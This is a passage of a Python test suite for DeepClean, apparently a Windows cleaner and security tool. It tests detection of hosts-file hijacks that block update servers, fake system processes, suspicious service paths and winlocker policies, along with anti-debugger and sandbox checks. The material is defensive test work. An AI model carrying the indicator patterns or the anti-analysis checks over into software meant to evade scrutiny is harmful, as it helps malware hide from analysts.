        old_roots = zerotrace._shortcut_roots
        zerotrace._shortcut_roots = lambda: [tmp]
        # «исходник» с именем DeepClean.py — НЕ ярлык, трогать нельзя
        with open(os.path.join(tmp, 'DeepClean.py'), 'w', encoding='utf-8') as fh:
            fh.write('# исходник самой программы')
        # ярлык старой сборки с мёртвой целью — законная находка M82
        dead = os.path.join(tmp, 'DeepClean.lnk')
        with open(dead, 'wb') as fh:
            fh.write('C:\\old\\DeepClean\\DeepClean.exe'.encode('utf-16-le'))
        out = zerotrace._fs_self_traces()
        targets = [f.target for f in out]
        assert not any(t.endswith('DeepClean.py') for t in targets), targets
        assert dead in targets, targets
    finally:
        zerotrace._shortcut_roots = old_roots
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_hibernate_state_and_titles():
    """Гибернация M85: чтение состояния и названия режимов (кроссплатформенно).

    hibernate_state не падает вне Windows (пустые поля, режим None/off),
    названия режимов человекочитаемы, CLI status работает с кодом 0.
    """
    from modules import hibernate
    st = hibernate.hibernate_state()
    assert isinstance(st, dict)
    assert st['mode'] in (None, 'off', 'reduced', 'full')
    assert 'RAM' in hibernate._mode_title('full') or 'полный' in hibernate._mode_title('full')
    assert 'reduced' in hibernate._mode_title('reduced')
    rc = hibernate.run_cli('status')
    assert rc == 0
    assert hibernate.run_cli('абракадабра') == 4


@test
def t_hibernate_scan_and_backup():
    """Гибернация M85: скан возвращает отчётные находки; бэкап в RAM работает.

    В пользовательском режиме (admin=False) предложение 'reduced' не
    создаётся — только диагностика; remember_backup/restore_backup хранят
    исходное состояние до конца сессии (zero-trace).
    """
    from modules import hibernate
    tmp = tempfile.mkdtemp(prefix='dc_hb_')
    try:
        app = make_app(tmp, dry=True)
        out = hibernate.scan_hibernate(app)
        assert out, 'скан M85 обязан вернуть хотя бы отчёт состояния'
        assert all(f.action == 'report' for f in out), 'без admin — только отчёты'
        app.remember_backup('hibernate', {'mode': 'full', 'size': 6800000000})
        assert app.restore_backup('hibernate') == {'mode': 'full', 'size': 6800000000}
        # clean в dry-run: считаем, ничего не меняя
        from core.model import Finding
        f = Finding(module='M85', kind='hibernate_reduce', target='C:\\hiberfil.sys',
                    action='delete', extra={'hibernate_mode': 'reduced'})
        r = hibernate.clean_hibernate(app, [f])
        assert r.done == 1 and r.failed == 0
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_onlinethreat_offline_and_hashes():
    """Онлайн-угрозы M86: офлайн-деградация и потоковый SHA-256.

    Без сети модуль возвращает одну отчётную находку; _sha256 считает
    хэш потоково и совпадает с hashlib; неизвестный API-ключ не нужен
    для базовой проверки (MalwareBazaar анонимен).
    """
    from modules import onlinethreat
    tmp = tempfile.mkdtemp(prefix='dc_ot_')
    try:
        data = os.urandom(300000)
        p = os.path.join(tmp, 'sample.exe')
        with open(p, 'wb') as fh:
            fh.write(data)
        import hashlib
        assert onlinethreat._sha256(p) == hashlib.sha256(data).hexdigest()
        assert onlinethreat._sha256(os.path.join(tmp, 'missing.exe')) == ''
        # офлайн-режим: единственная находка 'нет сети'
        old = onlinethreat.has_network
        onlinethreat.has_network = lambda timeout=2.5: False
        try:
            app = make_app(tmp)
            out = onlinethreat.scan_online_threat(app)
            assert len(out) == 1 and out[0].kind == 'net_offline'
            assert out[0].action == 'report'
        finally:
            onlinethreat.has_network = old
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_onlinethreat_zero_disk_contract():
    """M86: контракт «ничего на диск» — модуль не пишет файлов.

    Прогон с замоканной сетью (без реальных запросов) не создаёт в
    рабочем каталоге никаких файлов: ни кэша, ни логов, ни баз.
    """
    from modules import onlinethreat
    tmp = tempfile.mkdtemp(prefix='dc_zd_')
    try:
        before = set(os.listdir(tmp))
        old_net = onlinethreat.has_network
        old_prods = onlinethreat._installed_risky_products
        onlinethreat.has_network = lambda timeout=2.5: True
        onlinethreat._installed_risky_products = lambda: []
        try:
            app = make_app(tmp)
            out = onlinethreat.scan_online_threat(app)
            assert isinstance(out, list)
        finally:
            onlinethreat.has_network = old_net
            onlinethreat._installed_risky_products = old_prods
        assert set(os.listdir(tmp)) == before, 'M86 не должен создавать файлы'
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_parallel_clean_findings():
    """Параллельная очистка v3.7: 20 независимых удалений в пуле потоков.

    run_module_clean с >= 8 находками delete выполняется параллельно:
    все файлы удаляются, счётчики сходятся (total=done=20, failed=0),
    результат эквивалентен последовательному прогону.
    """
    from core.scanner import run_module_clean
    from modules import get_mod
    tmp = tempfile.mkdtemp(prefix='dc_pc_')
    try:
        app = make_app(tmp, dry=False)
        paths = []
        for i in range(20):
            p = os.path.join(tmp, f'junk_{i:02d}.tmp')
            with open(p, 'wb') as fh:
                fh.write(os.urandom(64))
            paths.append(p)
        findings = [Finding(module='M01', kind='file', target=p, action='delete') for p in paths]
        r = run_module_clean(app, get_mod('M01'), findings)
        assert r.total == 20 and r.done == 20 and r.failed == 0, (r.total, r.done, r.failed)
        assert not any(os.path.exists(p) for p in paths)
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_ads_aggregation_and_consts():
    """M67 ADS: агрегация по файлам, константы и dry-run очистки (v3.7).

    ADS_FINDINGS_MAX ограничивает находки; clean_ads в dry-run только
    считает (включая несколько потоков в одной находке); вне Windows скан
    возвращает пустой список без ошибок.
    """
    from core.consts import ADS_FINDINGS_MAX, ADS_MAX_FILES
    from modules import adsscan, get_mod
    assert ADS_FINDINGS_MAX == 2000 and ADS_MAX_FILES >= 10000
    assert get_mod('M67')['clean'] is adsscan.clean_ads
    tmp = tempfile.mkdtemp(prefix='dc_ads_')
    try:
        app = make_app(tmp, dry=True)
        # Герметично (v3.7.4): корни ADS подменяются пустыми — на Windows
        # реальный скан шёл бы по Downloads/Desktop пользователя (минуты
        # работы и недетерминированный итог из-за Zone.Identifier).
        orig_roots = adsscan._roots
        adsscan._roots = lambda a: []
        try:
            assert adsscan.scan_ads(app) == []
        finally:
            adsscan._roots = orig_roots
        f = Finding(module='M67', kind='ads', target=os.path.join(tmp, 'a.bin'),
                    action='ads_delete', extra={'file': os.path.join(tmp, 'a.bin'),
                                                'streams': ['zone.identifier', 'hidden']})
        r = adsscan.clean_ads(app, [f])
        assert r.total == 2 and r.done == 2 and r.failed == 0
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_crypter_roundtrip_and_tamper():
    """Шифрование данных продукта: core.crypter (v3.7).

    Round-trip encrypt/decrypt сходится; одинаковый plaintext даёт разные
    контейнеры (уникальные salt/nonce); подмена последнего байта ловится
    ValueError; неверный секрет тоже отклоняется.
    """
    from core import crypter
    for secret in ('', 'секрет сборки', crypter.random_secret(8)):
        msg = 'deepclean payload тест'.encode('utf-8')
        blob = crypter.encrypt(secret, msg)
        assert crypter.decrypt(secret, blob) == msg
    b1 = crypter.encrypt('k', b'same')
    b2 = crypter.encrypt('k', b'same')
    assert b1 != b2, 'salt/nonce должны быть уникальны'
    bad = b1[:-1] + bytes([b1[-1] ^ 1])
    try:
        crypter.decrypt('k', bad)
        raise AssertionError('подмена не обнаружена')
    except ValueError:
        pass
    try:
        crypter.decrypt('другой-секрет', b1)
        raise AssertionError('чужой секрет принят')
    except ValueError:
        pass


@test
def t_payload_container_cycle():
    """Контейнер данных продукта: core.payload (v3.7).

    Сборка блоба, запись зашифрованного контейнера, загрузка ТОЛЬКО в RAM
    и обнаружение подмены; отсутствие файла — норма (открытая сборка).
    """
    from core import crypter, payload
    tmp = tempfile.mkdtemp(prefix='dc_pl_')
    try:
        blob = payload.build_payload_blob('9.9.9', {'DeepClean.exe': 'a' * 64}, notes='тест')
        p = os.path.join(tmp, payload.PAYLOAD_FILE)
        crypter.encrypt_file(p, payload.effective_secret(''), blob)
        res = payload.load_payload(base=tmp)
        assert res['present'] and res['ok'], res
        assert res['data']['version'] == '9.9.9'
        assert res['data']['manifest']['DeepClean.exe'] == 'a' * 64
        assert 'ЗАЩИЩЁННАЯ СБОРКА' in payload.status_line(res)
        # подмена
        raw = bytearray(open(p, 'rb').read())
        raw[30] ^= 0xFF
        open(p, 'wb').write(bytes(raw))
        res2 = payload.load_payload(base=tmp)
        assert res2['present'] and not res2['ok'] and res2['error']
        assert 'ПОВРЕЖДЁН' in payload.status_line(res2)
        # отсутствие контейнера — открытая сборка
        os.remove(p)
        res3 = payload.load_payload(base=tmp)
        assert not res3['present'] and not res3['ok']
        assert 'открытая сборка' in payload.status_line(res3)
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_hibernate_and_online_registered():
    """Реестр: M85/M86 зарегистрированы с корректными метаданными.

    M85 — уровень 2, работает без admin (скан), с clean-колбэком;
    M86 — уровень 2, report-only; оба входят в L2/L3 и smart-прогон.
    """
    m85, m86 = get_mod('M85'), get_mod('M86')
    assert m85['admin'] is False and callable(m85['clean'])
    assert m85['key'] in {x['key'] for x in by_level(2)}
    assert m86['admin'] is False and m86['clean'] is None
    assert m86['key'] in {x['key'] for x in by_level(3)}
    assert m85['id'] == 'M85' and m86['id'] == 'M86'


@test
def t_vmhosts_module():
    """Виртуальные машины M87: классификация артефактов и безопасность.

    В каталоге-макете ВМ VMware: .lck-блокировка, vmware.log, Win10.vmem,
    Win10.vmdk и чекпоинт Win10-000001.vmdk. При остановленном гипервизоре
    lck/log идут в delete, память/диски/снапшоты — в report; при
    запущенном гипервизоре ВСЁ переводится в report; clean удаляет только
    безопасные находки (vmem/диски не трогаются).

    Герметичность (v3.8.6): раньше первый скан звал НАСТОЯЩИЙ
    vm_hosts_running(), и на машине с работающим гипервизором (WSL2/Vmmem,
    Docker Desktop, vmcompute.exe у Hyper-V) все действия становились
    report-only — тест падал на живой машине, а не в коде. Теперь
    «гипервизор остановлен» фиксируется подменой на весь тест, реальная
    функция возвращается в finally; подмена на True проверяет защиту
    работающих ВМ без зависимости от окружения.
    """
    from modules import vmhosts
    tmp = tempfile.mkdtemp(prefix='dc_vm_')
    real_running = vmhosts.vm_hosts_running
    vmhosts.vm_hosts_running = lambda *a, **k: False
    try:
        vm = os.path.join(tmp, 'Win10')
        os.makedirs(os.path.join(vm, 'Win10.vmx.lck'))
        for name, data in (('vmware.log', b'log' * 100), ('Win10.vmem', b'M' * 4096),
                           ('Win10.vmdk', b'D' * 4096), ('Win10-000001.vmdk', b'S' * 2048)):
            with open(os.path.join(vm, name), 'wb') as fh:
                fh.write(data)
        app = make_app(tmp)
        findings = vmhosts.scan_vm_artifacts(app, roots=[vm])
        kinds = {f.kind: f for f in findings}
        assert 'vm_lock' in kinds and kinds['vm_lock'].action == 'delete'
        assert 'vm_log' in kinds and kinds['vm_log'].action == 'delete'
        assert kinds['vm_mem'].action == 'report'
        assert kinds['vm_disk'].action == 'report'
        assert kinds['vm_snap'].action == 'report'
        assert 'vm_summary' in kinds
        # Гипервизор запущен: любые находки только отчётные (защита живых ВМ).
        vmhosts.vm_hosts_running = lambda *a, **k: True
        try:
            findings2 = vmhosts.scan_vm_artifacts(app, roots=[vm])
            assert all(f.action == 'report' for f in findings2), 'при работающем гипервизоре только отчёт'
            res = vmhosts.clean_vm_artifacts(app, findings2)
            assert res.done == 0 and res.skipped >= 1, 'clean при работающем гипервизоре отменяется'
        finally:
            vmhosts.vm_hosts_running = lambda *a, **k: False
        # Clean на остановленной ВМ: lck/log удаляются, память и диски живут.
        res = vmhosts.clean_vm_artifacts(app, findings)
        assert res.failed == 0 and res.done >= 2, res.errors
        assert os.path.isfile(os.path.join(vm, 'Win10.vmem'))
        assert os.path.isfile(os.path.join(vm, 'Win10.vmdk'))
        assert not os.path.exists(os.path.join(vm, 'Win10.vmx.lck'))
        assert not os.path.isfile(os.path.join(vm, 'vmware.log'))
        # Реестр: M87 зарегистрирован, уровень 2, clean-колбэк на месте.
        m87 = get_mod('M87')
        assert m87['level'] == 2 and callable(m87['scan']) and callable(m87['clean'])
    finally:
        vmhosts.vm_hosts_running = real_running
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_selfguard_environment():
    """Защита среды выполнения: selfguard.analyze_environment/guard_runtime.

    Анализ возвращает полную структуру (отладчик/ВМ/песочница/вердикт),
    согласованную с сигналами; guard_runtime(strict=False) возвращает тот
    же отчёт и не завершает процесс; на диск ничего не пишется.
    """
    from core import selfguard
    before = set(os.listdir('.'))
    rep = selfguard.analyze_environment()
    assert set(rep) >= {'debugger', 'vm', 'sandbox', 'score', 'verdict'}
    assert rep['verdict'] in ('чисто', 'внимание', 'опасно')
    assert isinstance(rep['score'], int) and 0 <= rep['score'] <= 100
    dbg, dbg_signals = rep['debugger']
    assert isinstance(dbg, bool) and isinstance(dbg_signals, list)
    assert dbg == bool(dbg_signals), 'флаг отладчика согласован со списком сигналов'
    assert set(rep['vm']) >= {'is_guest', 'signals', 'host_software'}
    assert rep['vm']['is_guest'] == bool(rep['vm']['signals'])
    assert set(rep['sandbox']) >= {'suspected', 'signals'}
    rep2 = selfguard.guard_runtime(strict=False)
    assert rep2['score'] == rep['score'] and rep2['verdict'] == rep['verdict']
    assert set(os.listdir('.')) == before, 'анализ среды не должен создавать файлы'


@test
def t_online_files_scan_offline():
    """Пробив файлов по онлайн-базам: onlinethreat (офлайн-режим, v3.7.3).

    collect_file_hashes считает правильные SHA-256 и ограничивается
    max_files; scan_paths_online без сети возвращает одну отчётную находку
    и ничего не пишет на диск.
    """
    import hashlib as _hl
    from modules import onlinethreat
    tmp = tempfile.mkdtemp(prefix='dc_of_')
    try:
        for i in range(3):
            with open(os.path.join(tmp, f'app{i}.exe'), 'wb') as fh:
                fh.write(bytes([i]) * 1024)
        with open(os.path.join(tmp, 'notes.txt'), 'w') as fh:
            fh.write('не исполняемый — не проверяется')
        pairs = onlinethreat.collect_file_hashes([tmp], max_files=2)
        assert len(pairs) == 2, 'max_files ограничивает выборку'
        by_name = {os.path.basename(p): s for p, s in pairs}
        assert set(by_name) <= {f'app{i}.exe' for i in range(3)}
        for name, sha in by_name.items():
            assert sha == _hl.sha256(bytes([int(name[3])]) * 1024).hexdigest(), name
        # Файл напрямую (не каталог) тоже принимается.
        single = onlinethreat.collect_file_hashes([os.path.join(tmp, 'app0.exe')])
        assert len(single) == 1 and single[0][1] == by_name.get('app0.exe', single[0][1])
        # Офлайн: одна честная отчётная находка, ноль файлов на диске.
        before = set(os.listdir('.'))
        app = make_app(tmp)
        findings = onlinethreat.scan_paths_online(app, [tmp], online=False)
        assert len(findings) == 1 and findings[0].action == 'report'
        assert findings[0].kind == 'net_offline'
        assert set(os.listdir('.')) == before, 'пробив не должен писать файлы'
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_monitor_critical_procs():
    """Проверка csrss-защиты: monitor.classify_critical_procs.

    Легитимные smss/csrss из System32 не помечаются; фейковый csrss.exe из
    Temp и services.exe из SysWow64 помечаются как маскировка; процесс с
    недоступным путём (lsass без exe) не осуждается; посторонние имена
    (explorer) не проверяются вовсе. Пути строятся os.path.join — тест
    работает на любой платформе.
    """
    from modules import monitor
    root = 'C:' + os.sep + 'Windows'
    legit_csrss = os.path.join(root, 'System32', 'csrss.exe')
    legit_smss = os.path.join(root, 'System32', 'smss.exe')
    fake_csrss = os.path.join(os.path.expanduser('~'), 'AppData', 'Local', 'Temp', 'csrss.exe')
    fake_services = os.path.join(root, 'SysWow64', 'services.exe')
    procs = [
        {'pid': 100, 'name': 'csrss.exe', 'exe': legit_csrss},
        {'pid': 101, 'name': 'smss.exe', 'exe': legit_smss},
        {'pid': 102, 'name': 'csrss.exe', 'exe': fake_csrss},
        {'pid': 103, 'name': 'explorer.exe', 'exe': fake_csrss},
        {'pid': 104, 'name': 'lsass.exe', 'exe': ''},
        {'pid': 105, 'name': 'services.exe', 'exe': fake_services},
    ]
    bad = monitor.classify_critical_procs(procs, root)
    assert len(bad) == 2, bad
    assert {b['name'] for b in bad} == {'csrss.exe', 'services.exe'}
    assert {b['pid'] for b in bad} == {102, 105}
    assert monitor.classify_critical_procs([], root) == []


@test
def t_monitor_winlocker_policies():
    """Проверка политик винлокера: monitor.winlocker_policy_violations.

    Сработавшие политики (значение 1/'1') находятся по всей таблице
    WINLOCKER_POLICY_KEYS; нулевые и отсутствующие не помечаются.
    """
    from core.consts import WINLOCKER_POLICY_KEYS
    from modules import monitor
    assert len(WINLOCKER_POLICY_KEYS) >= 10
    assert {'DisableTaskMgr'} <= {x[1] for x in WINLOCKER_POLICY_KEYS}
    state = {}
    tbl = list(WINLOCKER_POLICY_KEYS)
    for i, entry in enumerate(tbl):
        # треть записей — сработавшие ('1'), треть — нулевые (0), треть — None
        if i % 3 == 0:
            state[(entry[0], entry[1])] = '1'
        elif i % 3 == 1:
            state[(entry[0], entry[1])] = 0
        else:
            state[(entry[0], entry[1])] = None

    def reader(key, name):
        return state.get((key, name))

    want = {tbl[i][1] for i in range(len(tbl)) if i % 3 == 0}
    assert want
    v = monitor.winlocker_policy_violations(reader)
    assert {x[1] for x in v} == want
    assert monitor.winlocker_policy_violations(lambda k, n: None) == []


@test
def t_monitor_hosts_service_blocks():
    """Проверка hosts-безопасности сервисов: monitor.hosts_service_blocks.

    Блокировка update.microsoft.com и www.update.drweb.com (антивирусные
    базы/обновления) находится, комментарии и посторонние домены — нет.
    """
    from core.consts import HOSTS_SERVICE_DOMAINS
    from modules import monitor
    assert 'update.microsoft.com' in HOSTS_SERVICE_DOMAINS
    assert 'update.drweb.com' in HOSTS_SERVICE_DOMAINS
    text = ('# hosts\n'
            '127.0.0.1 localhost\n'
            '0.0.0.0 update.microsoft.com\n'
            '127.0.0.1 www.update.drweb.com\n'
            '# 0.0.0.0 update.eset.com\n'
            '10.0.0.5 evil.example\n')
    blocks = monitor.hosts_service_blocks(text)
    assert {(n, i) for _l, i, n in blocks} == {('update.microsoft.com', '0.0.0.0'),
                                                ('www.update.drweb.com', '127.0.0.1')}
    assert monitor.hosts_service_blocks('') == []
    assert monitor.hosts_service_blocks('0.0.0.0 ads.example\n') == []


@test
def t_monitor_services_classify():
    """Проверка классификации служб: monitor.classify_service_path.

    Бинарник в пользовательском каталоге (AppData) с кавычками и
    аргументами — user_dir; бинарник службы в корне диска — root_file;
    легитимный путь в System32 — None (не помечается).
    """
    from modules import monitor
    appdata = os.path.join(os.path.expanduser('~'), 'AppData', 'Roaming')
    evil = '"' + os.path.join(appdata, 'evil', 'svc.exe') + '" -k'
    verdict = monitor.classify_service_path('svc', evil, [appdata])
    assert verdict and verdict[0] == 'user_dir'
    assert verdict[1].endswith('svc.exe') and ' -k' not in verdict[1]
    system32 = os.path.join('C:', os.sep, 'Windows', 'System32')
    ok = monitor.classify_service_path('svc', os.path.join(system32, 'svchost.exe') + ' -k netsvcs',
                                       [appdata])
    assert ok is None
    root_file = os.path.join(os.sep, 'evil.exe')
    verdict2 = monitor.classify_service_path('svc', root_file, [])
    assert verdict2 and verdict2[0] == 'root_file'
    assert monitor.classify_service_path('svc', '', []) is None


@test
def t_monitor_module_scan():
    """М88 в реестре и скан возвращает список; hosts-находка реально находится.

    В реестре M88 уровня 1 с clean-колбэком; скан чистого окружения даёт
    отчётную находку. При подменённом SYSTEMROOT на тестовый каталог с
    hosts, блокирующим update.microsoft.com, скан выдаёт и отчётную
    находку домена, и действие hosts_restore — на любой платформе.
    """
    m = get_mod('M88')
    assert m and m['level'] == 1 and callable(m['clean'])
    tmp = tempfile.mkdtemp(prefix='dc_m88_')
    old_sr = os.environ.get('SYSTEMROOT')
    try:
        app = make_app(tmp)
        res = m['scan'](app)
        assert isinstance(res, list) and len(res) >= 1
        os.environ['SYSTEMROOT'] = tmp
        app.expander._cache = None
        etc = os.path.join(tmp, 'System32', 'drivers', 'etc')
        os.makedirs(etc, exist_ok=True)
        with open(os.path.join(etc, 'hosts'), 'w') as f:
            f.write('0.0.0.0 update.microsoft.com\n')
        out = m['scan'](app)
        assert any(f.name == 'update.microsoft.com' and f.risk == 'high' for f in out), \
            [f.name for f in out]
        assert any(f.action == 'hosts_restore' for f in out)
    finally:
        if old_sr is None:
            os.environ.pop('SYSTEMROOT', None)
        else:
            os.environ['SYSTEMROOT'] = old_sr
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_monitor_watch_cycle():
    """Мониторинг --watch: monitor.monitor_watch_cycle ловит изменение hosts.

    Первый такт запоминает хэш hosts (изменения нет), после правки hosts
    второй такт сообщает hosts_changed и алерт. Состояние передаётся
    между тактами словарём state (как в smart.watch_once).
    """
    tmp = tempfile.mkdtemp(prefix='dc_mwc_')
    old_sr = os.environ.get('SYSTEMROOT')
    try:
        os.environ['SYSTEMROOT'] = tmp
        etc = os.path.join(tmp, 'System32', 'drivers', 'etc')
        os.makedirs(etc, exist_ok=True)
        with open(os.path.join(etc, 'hosts'), 'w') as f:
            f.write('# чистый hosts\n')
        app = make_app(tmp)
        app.expander._cache = None
        from modules import monitor
        r1 = monitor.monitor_watch_cycle(app, {})
        assert r1['hosts_changed'] is False
        assert r1['state'].get('hosts_sha'), 'хэш hosts запомнен первым тактом'
        with open(os.path.join(etc, 'hosts'), 'w') as f:
            f.write('127.0.0.1 update.microsoft.com\n')
        r2 = monitor.monitor_watch_cycle(app, r1['state'])
        assert r2['hosts_changed'] is True
        assert any('hosts' in a for a in r2['alerts']), r2['alerts']
        # smart.watch_once тоже отдаёт состояние монитора (ключи контракта).
        from core import ransom, smart
        orig_detect = ransom.detect
        ransom.detect = lambda a, *args, **kw: []
        try:
            app.dry_run = True
            rep = smart.watch_once(app)
            for k in ('alerts', 'hosts_changed', 'fakes', 'policies', 'services'):
                assert k in rep, k
        finally:
            ransom.detect = orig_detect
    finally:
        if old_sr is None:
            os.environ.pop('SYSTEMROOT', None)
        else:
            os.environ['SYSTEMROOT'] = old_sr
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_verify_zip_manifest():
    """Проверка целостности pyz-архива: integrity.verify_zip (v3.7.6).

    Имена записей ZIP всегда разделены '/' (формат не знает os.sep):
    сверка манифеста проходит на любой платформе. Раньше на Windows
    rel.replace('/', os.sep) ломало ВСЕ имена — --verify-integrity
    ложно сообщал «отсутствует: ВСЁ» (провал t_build_dist_obfuscated).
    """
    import hashlib
    import zipfile as zf_mod
    from core import integrity
    tmp = tempfile.mkdtemp(prefix='dc_vz_')
    try:
        pyz = os.path.join(tmp, 'DeepClean.pyz')

        def build_zip(content, manifest=None):
            with zf_mod.ZipFile(pyz, 'w') as z:
                for name, data in content.items():
                    z.writestr(name, data)
                if manifest is None:
                    manifest = {n: hashlib.sha256(d).hexdigest() for n, d in content.items()}
                z.writestr(integrity.MANIFEST, json.dumps(manifest, indent=1, sort_keys=True))

        build_zip({'core/app.pyc': b'code', 'modules/mod.pyc': b'data'})
        with zf_mod.ZipFile(pyz) as z:
            checked, problems = integrity.verify_zip(z)
        assert checked == 2 and problems == [], (checked, problems)
        # подмена содержимого при том же манифесте — «изменён»
        build_zip({'core/app.pyc': b'EVIL', 'modules/mod.pyc': b'data'},
                  manifest={'core/app.pyc': hashlib.sha256(b'code').hexdigest(),
                            'modules/mod.pyc': hashlib.sha256(b'data').hexdigest()})
        with zf_mod.ZipFile(pyz) as z:
            checked, problems = integrity.verify_zip(z)
        assert checked == 2 and problems == ['изменён: core/app.pyc'], problems
        # отсутствие записи в архиве — «отсутствует»
        build_zip({'modules/mod.pyc': b'data'},
                  manifest={'core/app.pyc': hashlib.sha256(b'code').hexdigest(),
                            'modules/mod.pyc': hashlib.sha256(b'data').hexdigest()})
        with zf_mod.ZipFile(pyz) as z:
            checked, problems = integrity.verify_zip(z)
        assert problems == ['отсутствует: core/app.pyc'], problems
        # манифеста нет — None
        with zf_mod.ZipFile(pyz, 'w') as z:
            z.writestr('x.pyc', b'1')
        with zf_mod.ZipFile(pyz) as z:
            assert integrity.verify_zip(z) is None
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


# ===== DeepClean 3.7.7: новые тесты + изоляция (авто-вставка) =====
import os as _os
import sys as _sys


# ===================================================== изоляция крашей

def _run_single_test_cli():
    """--dc-only-test NAME: прогон одного теста в этом процессе."""
    # UTF-8 при работе через пайп (на русской Windows вывод в пайп кодируется
    # в cp1251 и русские символы отчётов/трассировок роняли процесс):
    # тот же приём, что и в main().
    for _s in (_sys.stdout, _sys.stderr):
        try:
            _s.reconfigure(encoding="utf-8", errors="replace",
                           line_buffering=True)
        except (AttributeError, ValueError, OSError):
            pass
    idx = _sys.argv.index("--dc-only-test")
    name = _sys.argv[idx + 1]
    fn = globals().get(name)
    if not callable(fn):
        print("DC_TEST_NO_SUCH_TEST " + name)
        raise SystemExit(2)
    fn()
    print("DC_TEST_OK")
    raise SystemExit(0)


def _run_test_isolated(test_name, timeout=300):
    """Один тест в ДОЧЕРНЕМ процессе: даже access violation не убивает
    весь гейт — тест честно помечается FAIL с полным выводом краша."""
    import subprocess
    here = _os.path.abspath(__file__)
    root = _os.path.dirname(_os.path.dirname(here))
    cmd = [_sys.executable, here, "--dc-only-test", test_name]
    try:
        p = subprocess.run(cmd, capture_output=True, text=True,
                           encoding="utf-8", errors="replace",
                           timeout=timeout, cwd=root)
    except subprocess.TimeoutExpired:
        return False, "TIMEOUT: " + test_name
    out = (p.stdout or "") + "\n" + (p.stderr or "")
    return (p.returncode == 0 and "DC_TEST_OK" in out), out


@test
def t_scanner_com_cleanup_and_cancel():
    """COM-очистка/отмена сканера — В ИЗОЛЯЦИИ: жёсткий краш subprocess
    не роняет весь прогон тестов (устойчивость гейта к ошибкам)."""
    ok, out = _run_test_isolated("_t_scanner_com_cleanup_and_cancel_impl")
    if not ok:
        tail = "\n".join(out.strip().splitlines()[-40:])
        print(tail)
        raise AssertionError(
            "scanner COM/cancel: краш или провал в изоляции — см. вывод выше")


# =========================================================== comguard

@test
def t_comguard_apartment_nesting():
    """ComApartment: вложенность, исключение внутри, корректная разборка."""
    from core import comguard
    with comguard.ComApartment():
        with comguard.ComApartment():
            pass
    try:
        with comguard.ComApartment():
            raise RuntimeError("boom-inside-apartment")
    except RuntimeError:
        pass
    # после исключения счётчик сброшен — новый вход работает
    with comguard.ComApartment():
        pass
    comguard.safe_gc_collect()
    # прямая пара, которую авто-патчер ставит вместо CoInitialize/CoUninitialize
    assert comguard.safe_co_init() or not comguard.com_available()
    comguard.release_and_uninit()   # не-Windows: просто safe_gc_collect


@test
def t_comguard_stress_no_crash():
    """30 циклов init/uninit + сборка мусора: access violation исключён.

    Используется ровно та пара, которой авто-патчер заменяет
    pythoncom.CoInitialize/CoUninitialize в core/scanner.py:
    safe_co_init() ... release_and_uninit() (gc.collect() ДО закрытия
    квартиры — деструкторы COM выполняются в живой квартире).
    """
    from core import comguard
    for _ in range(30):
        comguard.safe_co_init()   # внешняя квартира — не ошибка
        data = {"a": [1, 2, 3]}
        del data
        comguard.release_and_uninit()   # сборка мусора ДО CoUninitialize
    comguard.safe_gc_collect()


@test
def t_comguard_executor_roundtrip():
    """ComExecutor: результат, исключение в Future, остановка, перезапуск."""
    from core import comguard
    ex = comguard.ComExecutor("test")
    fut = ex.submit(lambda a, b: a + b, 2, 3)
    assert fut.result(timeout=15) == 5, "ComExecutor: неверный результат"
    bad = ex.submit(lambda: 1 / 0)
    try:
        bad.result(timeout=15)
        assert False, "ZeroDivisionError должен был дойти через Future"
    except ZeroDivisionError:
        pass
    assert ex.shutdown(timeout=15), "ComExecutor не остановился"
    # повторный запуск после остановки
    ex2 = comguard.ComExecutor("test2")
    assert ex2.submit(lambda: "ok").result(timeout=15) == "ok"
    assert ex2.shutdown(timeout=15)


# ======================================================== hostsmonitor

@test
def t_hosts_parse_and_classify():
    """Разбор и классификация hosts: чистая логика."""
    from core.hostsmonitor import parse_hosts, analyze
    text = (
        "# header\n"
        "\n"
        "127.0.0.1 localhost\n"
        "::1 localhost\n"
        "0.0.0.0 windowsupdate.microsoft.com\n"
        "127.0.0.1 google.com\n"
        "10.0.0.5 mydev.local\n"
        "# 127.0.0.1 commented.example\n"
    )
    an = analyze(text)
    assert an["counts"].get("ok", 0) >= 2, an
    assert an["counts"].get("critical", 0) >= 1, an
    assert an["counts"].get("suspicious", 0) >= 1, an
    assert an["verdict"] == "critical", an
    assert any(t["host"] == "windowsupdate.microsoft.com"
               for t in an["threats"]), an
    clean = analyze("# только комментарии\n")
    assert clean["verdict"] == "clean", clean
    # закомментированная угроза не активна
    quiet = analyze("127.0.0.1 localhost\n"
                    "# 0.0.0.0 windowsupdate.microsoft.com\n")
    assert quiet["verdict"] in ("custom", "clean"), quiet


@test
def t_hosts_monitor_restore_cycle():
    """ГЕРМЕТИЧНО (временная папка): автоликвидация угрозы hosts,
    карантин вредоносной версии, сохранность обычных правок пользователя."""
    import tempfile
    from core.hostsmonitor import HostsMonitor
    with tempfile.TemporaryDirectory(prefix="dc_hosts_t_") as td:
        hp = _os.path.join(td, "hosts")
        good = "127.0.0.1 localhost\n::1 localhost\n"
        with open(hp, "w", encoding="utf-8") as f:
            f.write(good)
        mon = HostsMonitor(hosts_path=hp,
                           backup_dir=_os.path.join(td, "b"),
                           quarantine_dir=_os.path.join(td, "q"),
                           mode="threat")
        mon.ensure_baseline()
        r0 = mon.run_once()
        assert r0["changed"] is False, r0
        # «злодей» заблокировал обновления безопасности
        evil = good + "0.0.0.0 windowsupdate.microsoft.com\n"
        with open(hp, "w", encoding="utf-8") as f:
            f.write(evil)
        r1 = mon.run_once()
        assert r1["changed"] is True and r1["verdict"] == "critical", r1
        assert r1.get("action") == "restore" and r1.get("restore_ok"), r1
        now = open(hp, "r", encoding="utf-8").read()
        assert "windowsupdate.microsoft.com" not in now, now
        assert "localhost" in now, now
        q = r1.get("quarantine")
        assert q and _os.path.exists(q) and "windowsupdate" in open(
            q, "r", encoding="utf-8").read(), q
